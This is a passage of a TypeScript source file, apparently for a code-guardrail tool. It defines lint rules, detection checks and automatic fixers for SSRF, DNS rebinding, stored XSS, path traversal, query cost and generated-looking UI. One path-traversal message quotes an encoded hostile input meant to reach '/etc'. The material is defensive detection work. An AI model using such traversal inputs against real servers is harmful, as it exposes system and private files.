        message: "This SSRF guard resolves the host, checks the addresses, and then hands the HOSTNAME to an HTTP client that resolves it a second time. The two answers are independent: a name that answers with a public address for the check and a private one for the connect (DNS rebinding, a zero-TTL record) reaches loopback, the LAN or the metadata service anyway. Vet the address inside the connection instead, so the check and the socket share one resolution: `safeFetch` from `@enigmax/utils/server` (`enigma add safe-fetch`) passes a vetting `lookup` to `http.request`; with undici, a per-request `Agent({ connect: { lookup } })` built from the SAME undici as the `fetch` you call; in Python, connect to the vetted IP and send the original Host/SNI. Re-check on every redirect hop. Mark the line `enigma:allow-dns-recheck` when the connection is pinned in a module this file does not show (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-untrusted-file-inline",
        label: "Stored files are served so they cannot run script",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 11813 candidate content-type lines, 9 findings in 5 files, 8 of them an uploaded or stored blob served with its own type and 1 an app's own runtime files.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-untrusted-file-inline",
        message: "A stored or fetched file is served back from this origin with the type it arrived with and nothing containing it. An uploaded SVG or HTML file - or a remote one proxied through - then runs its script as whoever opens it, with their session: stored XSS, reachable by anyone who can upload. Serve it with `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src 'none'; sandbox` and `Content-Disposition: attachment` unless the type is one a browser renders passively (raster images, PDF, audio, video); `downloadHeaders({ name, type, inline })` from `@enigmax/utils/server` (`enigma add safe-upload`) builds exactly that set, and `inspectUpload` decides the type from the bytes at upload time so an SVG renamed `.png` is still refused. Mark the line `enigma:allow-inline-content` when the bytes are the app's own build assets (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-path-join-from-input",
        label: "A path built from request input stays under its root",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py"],
        excludeFiles: INJECTION_EXCLUDES,
        // Measured: 10820 candidate join lines, 6 findings in 3 files, every one a route parameter joined into a served or written path.
        scope: "file",
        stage: "diff",
        fileCheck: "sec-path-join-from-input",
        message: "A filesystem path is joined from request input with nothing keeping it under its base. Route parameters arrive URL-decoded, so `..%2F..%2Fetc` is `../../etc`, and `path.join` normalises the `..` away before any later check could see it: the request reads or writes outside the directory it was meant for. Resolve and CONTAIN it: `resolveInside(root, ...segments)` from `@enigmax/utils/server` (`enigma add safe-upload`), or `const p = path.resolve(root, input); if (path.relative(root, p).startsWith(\"..\") || path.isAbsolute(path.relative(root, p))) refuse`; Python `Path(root, name).resolve().is_relative_to(Path(root).resolve())`; Express `res.sendFile(name, { root })`. For a stored upload, do not use the uploader's name on disk at all (`storageName`). Mark the line `enigma:allow-path-join` when the input is checked in a helper this file does not name (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    // SECOND WAVE (guardrails.md, "THE SECOND WAVE"): generated-UI tells, data-loading cost and
    // viewport sizing. The figure is findings / candidate lines over the corpus, every finding read
    // by hand; the stage follows the backlog.
    {
        id: "fe-sparkles-icon",
        label: "No sparkles glyph as the generic AI icon",
        files: UI_CODE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 352 candidate lines, 171 findings in 171 files, every one the sparkles glyph imported from an icon package (usage sampled: token counters, AI examples, "new" badges).
        scope: "file",
        stage: "diff",
        fileCheck: "fe-sparkles-icon",
        message: "The sparkles glyph is the stock icon for \"AI\" and \"new\", so it says nothing about what this control does. Use an icon that names the action (a pen for \"rewrite\", a list for \"summarize\", a wand only for an actual one-click transform), or no icon at all. Mark the line `enigma:allow-sparkles-icon` when the glyph is literally the subject (a sparkle/effects picker) (frontend-design).",
        severity: "block",
        skill: "frontend-design",
    },
    {
        id: "fe-purple-gradient",
        label: "No stock purple/indigo gradient",
        files: UI_STYLE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 3360 candidate lines, 133 findings in 100 files, every one a purple-family stop paired with a second hue (tonal ramps, spectra and glows into black excluded).
        scope: "file",
        stage: "diff",
        fileCheck: "fe-purple-gradient",
        message: "A purple/indigo/violet gradient (Tailwind's default indigo ramp, or purple fading into blue, pink or cyan) is the colour scheme every generated landing page ships with, so it reads as a template before anyone reads a word. Derive the accent from the subject's own world and the palette you planned: one solid accent colour, with tone steps of that hue for depth, and a gradient only when it encodes something (a range, a heat scale). Mark the line `enigma:allow-brand-gradient` when this gradient IS the brand (frontend-design).",
        severity: "block",
        skill: "frontend-design",
    },
    {
        id: "fe-gradient-text",
        label: "No gradient-filled text",
        files: UI_STYLE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 243 candidate lines, 129 findings in 75 files, every one gradient-filled text (shimmer labels and minified bundles excluded).
        scope: "file",
        stage: "diff",
        fileCheck: "fe-gradient-text",
        message: "Gradient-filled text (`bg-clip-text text-transparent`, `background-clip: text`) on a heading is one of the clearest tells of generated UI, and it costs legibility: contrast varies along the word and the text vanishes where the gradient meets the background. Set the heading in one solid colour and let size, weight and the display face carry the emphasis. Mark the line `enigma:allow-gradient-text` when the brief explicitly asks for it (frontend-design).",
        severity: "block",
        skill: "frontend-design",
    },
    {
        id: "fe-accent-stripe",
        label: "No coloured stripe on a rounded card",
        files: UI_STYLE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 403 candidate lines, 68 findings in 37 files, every one a 2-8px left stripe on a box whose left corners are rounded.
        scope: "file",
        stage: "diff",
        fileCheck: "fe-accent-stripe",
        message: "A thick coloured left border on a rounded box is the template callout: the stripe fights the radius and repeats what the text already says. For a real status use a status icon plus a tinted background, or a labelled badge; for plain emphasis use none. A quote or a nested thread keeps its rule only on a square edge (drop the radius). Mark the line `enigma:allow-accent-stripe` when the design system defines this component (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-emoji-icon",
        label: "Emoji are content, never icons or bullets",
        files: UI_CODE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 2407 candidate lines, 192 findings in 83 files, every one an emoji opening a label, heading, list item or `icon` value (Ink terminal UIs, replayed terminal output and gitmoji samples excluded).
        scope: "file",
        stage: "diff",
        fileCheck: "fe-emoji-icon",
        message: "An emoji is standing in for an icon or a list bullet. Emoji render differently on every platform (and as blank boxes on some), clash with the icon set's stroke and grid, and are read aloud by screen readers (\"rocket, Fast deploys\"). Use the project's icon library with `aria-hidden` on the glyph, or a styled list marker; keep emoji only where they are the content itself (a reaction, a message, an emoji picker). Mark the line `enigma:allow-emoji-icon` when that is the case (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "ui-powered-by-buzzword",
        label: "No \"powered by AI\" copy",
        files: UI_CODE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 51 "powered by" lines, 0 findings (every one names a provider or a product), so EDIT stage.
        scope: "file",
        fileCheck: "ui-powered-by-buzzword",
        message: "\"Powered by AI\" / \"powered by cutting-edge technology\" is a generated-copy tell: it names no provider and tells the reader nothing they act on. Say what the feature does for them (\"Drafts a reply from the thread\"), or drop the line. A real attribution names the provider (\"Powered by Stripe\") and is not matched. Mark the line `enigma:allow-powered-by` when the phrase is quoted on purpose (technical-writing-policy).",
        severity: "block",
        skill: "technical-writing-policy",
    },
    {
        id: "ui-chat-residue",
        label: "No chat-assistant residue in shipped copy",
        files: UI_CODE_FILES,
        // A sample tree may show real model output on purpose (an eval report replaying a refusal).
        excludeFiles: [...TELL_EXCLUDES, "**/examples/**", "examples/**"],
        // Measured: 5 candidate lines, 0 findings (a bio's "as an AI engineer" and an eval sample page excluded), so EDIT stage.
        scope: "file",
        fileCheck: "ui-chat-residue",
        message: "Text a chat assistant left behind is in shipped copy: \"As an AI\", \"I hope this helps\", an unfilled `[Your Company]` placeholder, or a link carrying `utm_source=chatgpt`. Delete the residue, fill every placeholder with the real value (or ask for it), and strip the tracking parameter from the URL. Mark the line `enigma:allow-chat-residue` when the text is quoted on purpose (technical-writing-policy).",
        severity: "block",
        skill: "technical-writing-policy",
    },
    {
        id: "ui-ai-vocabulary",
        label: "No generated-copy vocabulary in UI text",
        files: UI_CODE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 1844 candidate lines, 19 findings in 17 files, every one marketing copy ("seamlessly integrates", "leverage machine learning").
        scope: "file",
        stage: "diff",
        fileCheck: "ui-ai-vocabulary",
        message: "UI copy uses the vocabulary that marks text as generated (delve, seamless, leverage, robust, tapestry, testament). Say the concrete thing: \"Leverage robust tooling to unlock seamless deploys\" -> \"Deploy with one command\". Mark the line `enigma:allow-ai-vocabulary` when the word is literal (a \"robust\" statistical estimator) (technical-writing-policy).",
        severity: "block",
        skill: "technical-writing-policy",
    },
    {
        id: "db-unbounded-read",
        label: "Request-serving reads are bounded",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.tsx", "*.jsx"],
        excludeFiles: [...TELL_EXCLUDES, ...DB_SCRIPT_EXCLUDES],
        // Measured: 4021 candidate lines, 17 findings in 13 files, every one a whole-table list in a route, action or router (4 filter the result in JS afterwards).
        scope: "file",
        stage: "diff",
        fileCheck: "db-unbounded-read",
        message: "This request-serving code reads a whole table: a `findMany` with no `where`, `take` or `cursor`, or a `db.select().from(t)` with no `.where(`/`.limit(`. The table's row count becomes the response size, the memory held and the endpoint's latency, and it grows without anyone changing the code. Bound it: `take` plus cursor pagination (`take: 50, cursor: { id }, skip: 1`), Drizzle `.limit(50)` with a keyset `where`, and filter in the query rather than in application code. Mark the line `enigma:allow-unbounded-read` when the table is a small fixed lookup (plans, roles, locales) (database-expert).",
        severity: "block",
        skill: "database-expert",
    },
    {
        id: "db-select-star",
        label: "Queries name their columns",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.py", "*.go", "*.java", "*.cs", "*.php", "*.rb"],
        excludeFiles: [...TELL_EXCLUDES, ...DB_SCRIPT_EXCLUDES],
        // Measured: 863 candidate lines, 708 findings in 218 files, every one a named table read whole - a real backlog, hence the diff stage.
        scope: "file",
        stage: "diff",
        fileCheck: "db-select-star",
        message: "`SELECT *` in application code fetches every column, including the wide TEXT/JSONB ones the caller never reads, rules out an index-only scan, and silently changes shape when a migration adds a column. Name the columns the code uses: `SELECT id, name, created_at FROM ...` (on an ORM, an explicit `select`). Mark the line `enigma:allow-select-star` for a genuine whole-row copy (an export, a backup) (database-expert).",
        severity: "block",
        skill: "database-expert",
    },
    {
        id: "db-query-in-loop",
        label: "No query per row (N+1)",
        files: ["*.ts", "*.js", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.tsx", "*.jsx"],
        excludeFiles: [...TELL_EXCLUDES, ...DB_SCRIPT_EXCLUDES],
        // Measured: 48323 loop lines, 49 findings in 40 files, every one a read awaited once per element of a row set.
        scope: "file",
        stage: "diff",
        fileCheck: "db-query-in-loop",
        message: "A database read is awaited inside a loop over rows: N+1, one round trip per element, so the endpoint's latency grows with the list. Fetch the set in one query and join in memory: `findMany({ where: { id: { in: ids } } })` then a `Map` by id, an `include`/join for the relation, or a `groupBy`/`GROUP BY` for per-row counts. Mark the line `enigma:allow-query-in-loop` when each iteration genuinely depends on the previous one (database-expert).",
        severity: "block",
        skill: "database-expert",
    },
    {
        id: "fe-fixed-width",
        label: "A wide layout width gives way on a phone",
        files: UI_STYLE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 2442 candidate lines, 84 findings in 64 files, every one a modal, popover, panel or container wider than a phone with no cap or breakpoint.
        scope: "file",
        stage: "diff",
        fileCheck: "fe-fixed-width",
        message: "A layout width of 400px or more with nothing letting it shrink: on a 360-390px phone the element is cut off or forces the whole page to scroll sideways. Make the fixed size a cap instead: `w-full max-w-[640px]` (CSS `width: 100%; max-width: 640px`), or apply it from a breakpoint up (`w-full md:w-[640px]`, or an `@media (min-width: ...)` block). Mark the line `enigma:allow-fixed-width` when the element sits inside a horizontal scroller on purpose (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-static-viewport-height",
        label: "Viewport-height containers use the dynamic unit",
        files: UI_STYLE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 975 candidate lines, 661 findings in 559 files, every one a 100vh height with no dvh beside it.
        scope: "file",
        stage: "diff",
        fileCheck: "fe-static-viewport-height",
        message: "`100vh` (Tailwind `h-screen`/`min-h-screen`) is the viewport with the mobile browser toolbar HIDDEN, so while the toolbar shows, the bottom of this container - a footer, the last nav item, a submit button - sits underneath it. Use the dynamic unit: `h-dvh`/`min-h-dvh` (Tailwind 3.4+, `h-[100dvh]` before that), CSS `height: 100dvh` (keep a `100vh` line above it only as a fallback for old browsers). Mark the line `enigma:allow-viewport-height` when the element is desktop-only (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-arbitrary-text-size",
        label: "Font sizes come from the type scale",
        files: UI_CODE_FILES,
        excludeFiles: TELL_EXCLUDES,
        // Measured: 148561 findings in 22747 files across 23 product repos, every one a Tailwind arbitrary text size; 11px, 10px and 12px alone are 74% of them, mostly below text-xs.
        scope: "file",
        stage: "diff",
        fileCheck: "fe-arbitrary-text-size",
        message: "An arbitrary font size (`text-[11px]`, `text-[0.8125rem]`) sits outside the project's type scale, so the same role ends up 10px in one view and 12px in the next, and sizes under 12px are hard to read. Use the scale's named step (`text-xs`, `text-sm`, or the project's own token); if the design truly needs a size the scale lacks, add it to the theme once (`--text-2xs` / `theme.fontSize`) and use that name everywhere. A size the user asked for is applied exactly, as a token. Mark the line `enigma:allow-arbitrary-text-size` when the value is computed for a one-off canvas, chart or print layout (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
];

/**
 * Named project-level checks (return true when the convention is VIOLATED). These need
 * logic, so they are code, not data - unlike file-scope rules a user cannot add one via
 * JSON (add a function here instead). Keyed by GuardrailRule.check.
 */
export const PROJECT_CHECKS: Record<string, (projectRoot: string) => boolean> = {
    "ts-relational-no-prisma": (root) => {
        const pkg = readPkgDeps(root);
        if (!pkg) return false;
        const hasTs = "typescript" in pkg || existsSync(join(root, "tsconfig.json"));
        if (!hasTs) return false;
        const relational = ["typeorm", "sequelize", "knex", "drizzle-orm", "pg", "mysql", "mysql2", "better-sqlite3", "@mikro-orm/core"];
        if (!relational.some((d) => d in pkg)) return false;
        return !("prisma" in pkg || "@prisma/client" in pkg);
    },
};

/**
 * Named file-level checks (return one entry per violation). Same rationale as PROJECT_CHECKS:
 * they need logic rather than a line regex, so they are code and not user-authorable from JSON.
 * Keyed by GuardrailRule.fileCheck; `detail` is appended to the rule message.
 *
 * A check receives the file PATH as well as its content, because some conventions are only a
 * defect relative to something outside the file: whether the import extension is required is a
 * property of the project's module resolution, and whether an alias exists is a property of its
 * tsconfig. A check that needs neither simply ignores the second argument.
 */
/**
 * A NEW-password affordance on a SIGN-IN field.
 *
 * The five-bar meter, the generator and the breach check belong on a form that is CREATING a
 * password - registration, a reset, a change-password screen. On sign-in they are all wrong,
 * and each is wrong in its own way: the meter scores a password the visitor already has and
 * cannot change from here, so it is either noise or an accusation; the generator offers to
 * replace the one they are trying to type; and the breach check sends a hash of a real
 * credential on every sign-in attempt, which is a request nobody asked for.
 *
 * `autocomplete="current-password"` is the discriminator, and it is the browser's own: it is
 * how a page already tells a password manager "this is the existing one". A form that sets it
 * has declared which side it is on, so a file carrying both that and a new-password prop is
 * unambiguous - no guessing from a file name or a route.
 */
const CURRENT_PASSWORD = /autocomplete\s*=\s*["'{\s]*current-password/i;
const NEW_PASSWORD = /autocomplete\s*=\s*["'{\s]*new-password/i;
const NEW_PASSWORD_PROP = /(?:^|\s)(strength|generate|breach)(?:\s*=|\s*\}|\s*\/?>|\s|$)/;
/**
 * A line that DECLARES something of that name is not a field's prop. `type` and `return` are
 * deliberately NOT here: `type="password"` is on the very line being read, and a field is
 * routinely returned from a render.
 */
const NOT_A_JSX_PROP = /\b(?:const|let|var|function|import|export|interface)\b/;

export function newPasswordAffordanceOnSignIn(content: string): { line: number; detail: string; }[] {
    // A file with BOTH kinds of field is a change-password screen (the old one, then the new
    // one), where every prop below is exactly right.
    if (!CURRENT_PASSWORD.test(content) || NEW_PASSWORD.test(content)) return [];
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line) || NOT_A_JSX_PROP.test(line)) continue;
        const match = NEW_PASSWORD_PROP.exec(line);
        if (match) out.push({ line: i + 1, detail: `${match[1]} on a sign-in form` });
    }
    return out;
}

/**
 * British spellings with no American reading. Every alternative is a full British form, never a
 * bare stem: "optimistic", "organism", "analyses" (the plural of analysis), "programmer" and the
 * ARIA attribute built on the British past tense of "label" are correct American text and must
 * not match. The `cancel` family is left out on purpose: APIs (GitHub Actions among them) return
 * the double-l status as data. The alternatives are written split so this source never spells
 * the words it rejects.
 */
const BRITISH_SPELLING = new RegExp(
    `(?<![a-z])(?:${[
        "(?:col|behavi|fav|hon|neighb|flav|arm)(?:our)",
        "(?:initiali|organi|recogni|reali|normali|seriali|optimi|customi|prioriti|minimi|maximi|finali|synchroni|authori|utili|summari|categori|visuali|standardi|saniti|tokeni|memoi|capitali|locali|speciali|centrali|emphasi|apologi|critici|randomi|parameteri|characteri|generali|stabili|moderni|moneti|digiti|materiali|personali|globali|virtuali|neutrali)s(?:ations?|ing|able|e[drs]?)",
        "analys(?:ed|ing|ers?|e(?!s))",
        "(?:cent|fib)(?:re)[ds]?(?![a-z])",
        "lic(?:ence)s?(?![a-z])",
        "(?:defen|offen)(?:ce)(?![a-z])",
        "(?:mode|trave|signa)l(?:l)(?:ed|ing)",
        "labe(?:l)ling",
        "arte(?:fact)s?",
        "judge(?:ment)s?",
        "whi(?:lst)",
        "progra(?:mme)s?(?![a-z])",
        "catalo(?:gue)[ds]?",
    ].join("|")})`,
    "i",
);

/**
 * A translation file for a language other than English (`i18n/fr.ts`, `locales/pt-BR/app.json`):
 * French and its neighbors spell "utiliser" and "organisation" correctly, so British spelling
 * means nothing there. English (`en`, `en-US`) translations are still read.
 */
const OTHER_LANGUAGE_FILE = /(?:^|\/)(?:i18n|l10n|locales?|langs?|languages|translations|messages)\/(?:.*\/)?(?:fr|es|de|it|pt|nl|ca|eu|gl|pl|ru|uk|ja|zh|ko|ar|he|tr|sv|da|no|nb|fi|cs|sk|hu|ro|bg|el|hr|sr|sl|lt|lv|et|vi|th|id|ms|hi|fa)(?:[-_][a-z]{2,4})?(?:\.[a-z]+$|\/)/i;

/** Platform API names spelled the British way, which code has to call by that name (Web Audio). */
const PLATFORM_BRITISH_NAMES = /\b(?:AnalyserNode|AnalyserOptions|createAnalyser)\b/g;

/** The American form of a word BRITISH_SPELLING matched, keeping its case. */
function americanSpelling(word: string): string {
    const us = word.toLowerCase()
        .replace(/our/, "or")
        .replace(/(?<=[a-z]{3})is(?=ation|ing|able|e)/, "iz")
        .replace(/^analys/, "analyz")
        .replace(/^(cent|fib)re(d|s)?/, (_m, stem: string, end?: string) => `${stem}er${end === "d" ? "ed" : end ?? ""}`)
        .replace(/^licence/, "license").replace(/^defence$/, "defense").replace(/^offence$/, "offense")
        .replace(/ll(ed|ing)$/, "l$1")
        .replace(/^artefact/, "artifact").replace(/^judgement/, "judgment").replace(/^whilst$/, "while")
        .replace(/^programme/, "program")
        .replace(/^catalogue(d)?/, (_m, past?: string) => (past ? "cataloged" : "catalog"));
    if (word === word.toUpperCase()) return us.toUpperCase();
    return word[0] === word[0]!.toUpperCase() ? us[0]!.toUpperCase() + us.slice(1) : us;
}

/**
 * Every British spelling in the file, comments included: a comment or a doc line is exactly where
 * the dialect drifts, which is why this is a coded check and not a pattern rule (those skip
 * comment lines). URLs are dropped first, since a link to someone else's page keeps its slug.
 */
function britishSpellings(content: string, file: string): { line: number; detail: string; }[] {
    if (content.includes("enigma:allow-british") || OTHER_LANGUAGE_FILE.test(file.replace(/\\/g, "/"))) return [];
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    const global = new RegExp(BRITISH_SPELLING.source, "gi");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (/enigma:/.test(line) || line.length > MINIFIED_LINE) continue;
        // camelCase is split into words first, so `getColor` written the British way reads as two
        // words and the letter-boundary lookarounds work on identifiers as they do on prose.
        const text = line.replace(/\b(?:https?|file):\/\/\S+/gi, "").replace(PLATFORM_BRITISH_NAMES, "").replace(/([a-z])(?=[A-Z])/g, "$1 ");
        if (!BRITISH_SPELLING.test(text)) continue;
        // The match is extended to the end of its word in the same case, so FAVOURITE is quoted
        // whole while the camelCase split above still ends a word at the next capital.
        const words = [...text.matchAll(global)].map((m) => {
            const rest = text.slice(m.index + m[0].length);
            return m[0] + (m[0] === m[0].toUpperCase() ? /^[A-Z]*/ : /^[a-z]*/).exec(rest)![0];
        });
        out.push({ line: i + 1, detail: words.map((w) => `${w} -> ${americanSpelling(w)}`).join(", ") });
    }
    return out;
}

export const FILE_CHECKS: Record<string, (content: string, file: string) => { line: number; detail: string; }[]> = {
    "lang-american-spelling": (content, file) => britishSpellings(content, file),
    "proc-windows-hide": (content) => missingWindowsHide(content),
    "fe-server-first-mutation": (content) => serverFirstMutation(content),
    "fe-mutation-without-optimistic": (content) => mutationWithoutOptimisticUpdate(content),
    "perf-unbounded-fanout": (content) => unboundedFanout(content),
    "fe-textarea-size-bounds": (content) => textareaSizeBounds(content),
    "fe-icon-action-button": (content) => textActionButtons(content),
    "fe-view-blanked-while-loading": (content) => viewBlankedWhileLoading(content),
    "fe-truncated-value-unreachable": (content) => truncatedValueUnreachable(content),
    "fe-unbounded-remote-list": (content) => unboundedRemoteList(content),
    "fe-picker-without-server-search": (content) => pickerWithoutServerSearch(content),
    "fe-load-more-button": (content) => loadMoreButton(content),
    "fe-virtual-list-hand-rolled": (content) => handRolledVirtualList(content),
    "fe-page-await-no-boundary": (content, file) => pageAwaitWithoutBoundary(content, file),
    "fe-lazy-blank-fallback": (content) => lazyBlankFallback(content),
    "fe-skeleton-over-static-copy": (content, file) => staticCopySkeletoned(content, file),
    "fe-nav-flat-list": (content) => navFlatList(content),
    "ts-import-extension": (content, file) => extensionImports(content, file),
    "ts-alias-deep-relative": (content, file) => deepRelativeImports(content, file),
    "ts-alias-paths": (content, file) => missingPathAlias(content, file),
    "sec-operator-env-leak": (content) => operatorHomePathLeak(content),
    "sec-private-term": (content, file) => [...privateTermLeak(content), ...privateValueLeak(content, file)].sort((x, y) => x.line - y.line),
    "fe-new-password-affordance-on-signin": (content) => newPasswordAffordanceOnSignIn(content),
    "fe-context-menu-hand-rolled": (content) => handRolledContextMenu(content),
    "fe-selection-hand-rolled": (content) => handRolledSelection(content),
    "fe-color-picker-hand-rolled": (content) => handRolledColorPicker(content),
    "fe-lightbox-hand-rolled": (content) => handRolledLightbox(content),
    "fe-video-player-hand-rolled": (content) => handRolledVideoPlayer(content),
    "sec-2fa-reauth-prompt": (content) => twoFactorPasswordPrompt(content),
    "fe-select-hand-rolled": (content) => handRolledSelect(content),
    "fe-native-select-over-primitive": (content) => nativeSelectOverPrimitive(content),
    "fe-radio-hand-rolled": (content, file) => handRolledRadio(content, file),
    "fe-raw-img-over-component": (content, file) => rawImgOverComponent(content, file),
    "fe-native-title-tooltip": (content, file) => nativeTitleTooltip(content, file),
    "fe-toast-hand-rolled": (content) => handRolledToast(content),
    "fe-palette-hand-rolled": (content) => handRolledPalette(content),
    "sec-sql-built-from-values": (content, file) => sqlBuiltFromValues(content, file),
    "sec-shell-built-from-values": (content, file) => shellCommandFromValues(content, file),
    "sec-dynamic-code-execution": (content, file) => dynamicCodeExecution(content, file),
    "sec-tls-verification-off": (content, file) => insecureTls(content, file),
    "sec-cors-any-origin-credentials": (content, file) => credentialedAnyOrigin(content, file),
    "sec-unsafe-deserialization": (content) => unsafeDeserialization(content),
    "sec-markdown-html-unsanitized": (content) => unsanitizedMarkdownHtml(content),
    "fe-radix-overlay-no-portal": (content) => radixContentWithoutPortal(content),
    "sec-ssh-host-key-unverified": (content) => unverifiedSshHostKey(content),
    "ci-action-unpinned": (content) => unpinnedWorkflowAction(content),
    "ci-untrusted-checkout": (content) => untrustedCheckout(content),
    "ci-script-injection": (content) => untrustedTextInScript(content),
    "sec-secret-compare-timing": (content, file) => timingUnsafeSecretCompare(content, file),
    "sec-redirect-prefix-check": (content, file) => redirectPrefixCheck(content, file),
    "sec-open-redirect-from-input": (content, file) => redirectFromInput(content, file),
    "sec-ssrf-fetch-from-input": (content, file) => fetchUrlFromInput(content, file),
    "sec-ssrf-dns-recheck": (content) => dnsCheckThenFetch(content),
    "sec-untrusted-file-inline": (content, file) => storedFileServedInline(content, file),
    "sec-path-join-from-input": (content, file) => pathJoinedFromInput(content, file),
    "fe-sparkles-icon": (content) => sparklesIcon(content),
    "fe-purple-gradient": (content) => purpleGradient(content),
    "fe-gradient-text": (content, file) => gradientText(content, file),
    "fe-accent-stripe": (content, file) => accentStripe(content, file),
    "fe-emoji-icon": (content) => emojiAsIcon(content),
    "ui-powered-by-buzzword": (content) => poweredByBuzzword(content),
    "ui-chat-residue": (content) => chatResidue(content),
    "ui-ai-vocabulary": (content) => aiVocabulary(content),
    "db-unbounded-read": (content) => unboundedOrmRead(content),
    "db-select-star": (content, file) => selectStar(content, file),
    "db-query-in-loop": (content) => queryInLoop(content),
    "fe-fixed-width": (content, file) => fixedWidthNoGuard(content, file),
    "fe-static-viewport-height": (content, file) => staticViewportHeight(content, file),
    "fe-arbitrary-text-size": (content) => arbitraryTextSize(content),
    "be-no-leak-internal-error": (content) => leakedInternalError(content),
};

/**
 * Deterministic repairs, keyed by rule id and applied by the post-edit hook before anything is
 * reported. A violation code can fix costs the model nothing: no message, no turn, no tokens.
 * Everything else falls back to the normal block, which is the point - a fixer exists only where
 * the correct edit is mechanical and cannot be wrong.
 *
 * CONTRACT, and it is narrow on purpose: a fixer receives ONE line (the flagged one) and returns
 * its replacement, or null to decline. It can therefore never touch a byte the rule did not point
 * at. Declining is always safe; guessing is not, so a fixer returns null on anything ambiguous.
 * Coded here rather than declared in the rule for the same reason as FILE_CHECKS/PROJECT_CHECKS:
 * it needs logic, and a rule from ~/.enigma-guardrails.json must never be able to rewrite a file.
 */
export const FIXERS: Record<string, (line: string, file: string) => string | null> = {
    "fe-name-input-capitalize": (line, file) => {
        if (/autocapitalize/i.test(line)) return null;
        // Only a plain DOM <input>. A custom <Input>/<TextField>/<Controller> may not forward an
        // attribute it does not know, so writing one there would clear the rule while leaving the
        // field exactly as broken - the one outcome worse than reporting it.
        const tags = line.match(/<input\b/gi);
        if (!tags || tags.length !== 1) return null; // two inputs on one line: which one is ambiguous
        // JSX wants the DOM property casing; every other target takes the HTML attribute.
        const attr = /\.[jt]sx$/i.test(file) ? "autoCapitalize=\"words\"" : "autocapitalize=\"words\"";
        // Inserted straight after the tag name: valid wherever the tag is, and it needs no guess
        // about where the tag ENDS (it may well end several lines further down).
        return line.replace(/<input\b/i, `<input ${attr}`);
    },
    "fe-truncated-value-unreachable": (line, file) => {
        if (!/\.[jt]sx$/i.test(file)) return null; // the JSX attribute form only
        if (/title\s*=/.test(line)) return null;
        const tags = line.match(/<[a-z][a-z0-9]*\b/g);
        if (!tags || tags.length !== 1) return null; // two elements on one line: which one is ambiguous
        const match = CLIPPED_SIMPLE_VALUE.exec(line);
        if (!match) return null;
        const [, tag, attrs, expr] = match;
        // The clip must be on THIS element. A neighbour's `truncate` in the same line would
        // otherwise put the title on the wrong box.
        if (!CLIP_ONE_LINE.test(attrs!) || NOT_TEXT_BINDING.test(expr!)) return null;
        // A replacer FUNCTION, never a string: the replacement is built out of the file's own
        // source, so a `$&`, `` $` ``, `$'` or `$$` anywhere in the attributes or the expression
        // would otherwise be re-read by String.prototype.replace as a substitution token and splice
        // the wrong text in - a silent repair that corrupts the line it was meant to fix.
        const replacement = `<${tag}${attrs} title={${expr}}>`;
        return line.replace(`<${tag}${attrs}>`, () => replacement);
    },
};

/**
 * Apply every available fixer to a file's findings and re-check it. Returns what was fixed and
 * the findings that remain (re-derived from the file on disk, so a fixer that did not actually
 * clear its finding is reported rather than trusted).
 *
 * `stage` is what the re-check runs at, and it is why a DIFF-stage rule can carry a fixer at all:
 * re-checking at the edit stage would drop every diff-stage finding from `remaining`, reporting a
 * failed repair as a success. The caller decides which findings to hand over - the post-edit hook
 * passes a diff-stage finding only when it sits on a line that differs from HEAD, so a repair
 * never rewrites code the agent did not just write.
 */
export function applyFixes(file: string, findings: Finding[], stage: Stage = "edit"): { fixed: Finding[]; remaining: Finding[]; } {
    const fixable = findings.filter((f) => f.line && FIXERS[f.ruleId]);
    const whole = findings.filter((f) => f.line && CONTENT_FIXERS[f.ruleId]);
    if (!fixable.length && !whole.length) return { fixed: [], remaining: findings };
    let content: string;
    try { content = readFileSync(file, "utf8"); } catch { return { fixed: [], remaining: findings }; }
    const fixed: Finding[] = [];
    // A whole-file repair first (a call spanning lines has no single line to rewrite); a finding
    // counts as fixed only when the repair actually changed the file.
    for (const id of new Set(whole.map((f) => f.ruleId))) {
        const after = CONTENT_FIXERS[id]!(content, new Set(whole.filter((f) => f.ruleId === id).map((f) => f.line!)));
        if (after !== content) { content = after; fixed.push(...whole.filter((f) => f.ruleId === id)); }
    }
    const lines = content.split("\n");
    for (const f of fixable) {
        const idx = f.line! - 1;
        const before = lines[idx];
        if (before === undefined) continue;
        const after = FIXERS[f.ruleId]!(before, file);
        if (after === null || after === before) continue;
        lines[idx] = after;
        fixed.push(f);
    }
    if (!fixed.length) return { fixed: [], remaining: findings };
    try { writeFileSync(file, lines.join("\n")); }
